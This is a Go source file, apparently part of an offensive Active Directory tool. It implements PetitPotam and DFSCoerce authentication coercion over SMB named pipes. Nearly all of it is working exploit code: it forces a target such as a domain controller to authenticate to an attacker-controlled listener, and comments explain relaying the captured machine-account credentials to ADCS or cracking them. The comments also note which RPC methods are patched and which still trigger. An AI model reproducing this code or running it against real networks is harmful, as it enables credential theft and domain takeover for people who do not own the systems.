package smb

import (
	"bytes"
	"encoding/binary"
	"fmt"
	"net"
	"os"
	"time"

	"github.com/hirochachacha/go-smb2"
)

// Authentication coercion (PetitPotam / DFSCoerce): force a target — typically a
// DC — to authenticate to an attacker-controlled host over SMB by abusing an RPC
// method that takes an attacker-supplied UNC path. The captured machine-account
// auth is then relayed (e.g. to ADCS ESC8) or cracked. All of this rides the same
// DCERPC-over-SMB-named-pipe plumbing as winreg/svcexec (dcerpcBindTo/dcerpcCall).
//
// Interface UUIDs are in DCERPC wire layout: Data1/2/3 little-endian, Data4 as-is.

// MS-EFSR over \PIPE\lsarpc: c681d488-d850-11d0-8c52-00c04fd90f7e v1.0
var efsrLsarpcUUID = []byte{
	0x88, 0xd4, 0x81, 0xc6, 0x50, 0xd8, 0xd0, 0x11,
	0x8c, 0x52, 0x00, 0xc0, 0x4f, 0xd9, 0x0f, 0x7e,
}

// MS-EFSR over \PIPE\efsrpc: df1941c5-fe89-4e79-bf10-463657acf44d v1.0
var efsrEfsrpcUUID = []byte{
	0xc5, 0x41, 0x19, 0xdf, 0x89, 0xfe, 0x79, 0x4e,
	0xbf, 0x10, 0x46, 0x36, 0x57, 0xac, 0xf4, 0x4d,
}

// MS-DFSNM over \PIPE\netdfs: 4fc742e0-4a10-11cf-8273-00aa004ae673 v3.0
var dfsnmUUID = []byte{
	0xe0, 0x42, 0xc7, 0x4f, 0x10, 0x4a, 0xcf, 0x11,
	0x82, 0x73, 0x00, 0xaa, 0x00, 0x4a, 0xe6, 0x73,
}

// coerceDialPipe authenticates over SMB and opens an IPC$ named pipe ready for a
// DCERPC bind.
func coerceDialPipe(host, username, password, hash, domain, pipe string) (*smb2.Session, *smb2.Share, *smb2.File, error) {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:445", host), 8*time.Second)
	if err != nil {
		return nil, nil, nil, fmt.Errorf("connect %s:445: %w", host, err)
	}
	d := &smb2.Dialer{Initiator: newNTLMInitiator(username, password, hash, domain)}
	session, err := d.Dial(conn)
	if err != nil {
		conn.Close()
		return nil, nil, nil, fmt.Errorf("SMB auth: %w", err)
	}
	ipc, err := session.Mount("IPC$")
	if err != nil {
		session.Logoff()
		conn.Close()
		return nil, nil, nil, fmt.Errorf("mount IPC$: %w", err)
	}
	f, err := ipc.OpenFile(pipe, os.O_RDWR, 0)
	if err != nil {
		ipc.Umount()
		session.Logoff()
		conn.Close()
		return nil, nil, nil, fmt.Errorf("open \\PIPE\\%s: %w", pipe, err)
	}
	return session, ipc, f, nil
}

// efsMethods are MS-EFSR functions that take an attacker-supplied path. Each
// forces the target to reach \\listener\... . EfsRpcOpenFileRaw (opnum 0) is the
// ORIGINAL PetitPotam method and is widely PATCHED (it returns a fault and never
// connects), so the others are tried first; they commonly still trigger.
var efsMethods = []struct {
	name     string
	opnum    uint16
	openFlag bool // append a trailing [in] ULONG = 0
}{
	{"EfsRpcEncryptFileSrv", 4, false},
	{"EfsRpcDecryptFileSrv", 5, true},
	{"EfsRpcQueryUsersOnFile", 6, false},
	{"EfsRpcOpenFileRaw", 0, true},
}

// CoercePetitPotam tries the MS-EFSR coercion methods over \PIPE\lsarpc then
// \PIPE\efsrpc, returning as soon as one fires.
func CoercePetitPotam(host, username, password, hash, domain, listener string) (string, error) {
	pipes := []struct {
		pipe string
		uuid []byte
	}{
		{"lsarpc", efsrLsarpcUUID},
		{"efsrpc", efsrEfsrpcUUID},
	}

	var lastErr error = fmt.Errorf("no EFSR method triggered")
	for _, p := range pipes {
		session, ipc, pipe, err := coerceDialPipe(host, username, password, hash, domain, p.pipe)
		if err != nil {
			lastErr = err
			continue
		}
		res, err := func() (string, error) {
			defer session.Logoff()
			defer ipc.Umount()
			defer pipe.Close()

			if err := dcerpcBindTo(pipe, p.uuid, 1); err != nil {
				return "", fmt.Errorf("EFSR bind on %s: %w", p.pipe, err)
			}
			for _, m := range efsMethods {
				file := fmt.Sprintf(`\\%s\%s\file.txt`, listener, randTag())
				stub := new(bytes.Buffer)
				encodeNDRStringInline(stub, file)
				if m.openFlag {
					binary.Write(stub, binary.LittleEndian, uint32(0))
				}
				out, callErr := dcerpcCall(pipe, m.opnum, stub.Bytes(), 2)
				if callErr != nil {
					winregDebug(fmt.Sprintf("EFSR %s/%s err", p.pipe, m.name), []byte(callErr.Error()))
					continue // fault/blocked (e.g. patched OpenFileRaw) -> next method
				}
				code, ok := coercionTriggered(out)
				winregDebug(fmt.Sprintf("EFSR %s/%s status=%d", p.pipe, m.name, code), out)
				// EFS methods run in the caller's context and need a delegatable
				// token (RPC-level NTLMSSP) to make the network hop; with a plain
				// SMB-pipe bind they return ERROR_ACCESS_DENIED (5) and never
				// connect. So only a genuine path-reach status counts as triggered.
				if ok {
					return fmt.Sprintf("%s via \\PIPE\\%s (status %d) -> %s", m.name, p.pipe, code, file), nil
				}
			}
			return "", fmt.Errorf("no EFSR method triggered on \\PIPE\\%s", p.pipe)
		}()
		if err == nil {
			return res, nil
		}
		lastErr = err
	}
	return "", lastErr
}

// CoerceDFSCoerce fires MS-DFSNM NetrDfsAddStdRoot (opnum 12) at the target with
// ServerName pointing at the listener.
func CoerceDFSCoerce(host, username, password, hash, domain, listener string) (string, error) {
	server := fmt.Sprintf(`\\%s`, listener)

	session, ipc, pipe, err := coerceDialPipe(host, username, password, hash, domain, "netdfs")
	if err != nil {
		return "", err
	}
	defer session.Logoff()
	defer ipc.Umount()
	defer pipe.Close()

	if err := dcerpcBindTo(pipe, dfsnmUUID, 3); err != nil {
		return "", fmt.Errorf("DFSNM bind: %w", err)
	}
	// NetrDfsAddStdRoot: ServerName, RootShare, Comment (all [in,string]), ApiFlags
	stub := new(bytes.Buffer)
	encodeNDRStringInline(stub, server)
	encodeNDRStringInline(stub, randTag())
	encodeNDRStringInline(stub, randTag())
	binary.Write(stub, binary.LittleEndian, uint32(0)) // ApiFlags
	out, err := dcerpcCall(pipe, 12, stub.Bytes(), 2)
	if err != nil {
		return "", err
	}
	code, ok := coercionTriggered(out)
	if !ok {
		return "", fmt.Errorf("NetrDfsAddStdRoot did not trigger (status %d)", code)
	}
	return fmt.Sprintf("NetrDfsAddStdRoot via \\PIPE\\netdfs (status %d) -> %s", code, server), nil
}

// coercionTriggered reports whether a coercion method's return value indicates
// the target actually reached out to the supplied UNC path (i.e. authenticated).
// These methods return a single [out] long. ERROR_BAD_NETPATH (53) /
// ERROR_BAD_NET_NAME (67) mean the target connected and looked up the path —
// the canonical "coercion fired" signal (matching impacket/Coercer). A DCERPC
// fault (patched/blocked method) surfaces earlier as a call error, not here.
func coercionTriggered(stub []byte) (uint32, bool) {
	if len(stub) < 4 {
		return 0, false
	}
	code := binary.LittleEndian.Uint32(stub[:4])
	switch code {
	case 53, 67: // ERROR_BAD_NETPATH, ERROR_BAD_NET_NAME
		return code, true
	}
	return code, false
}
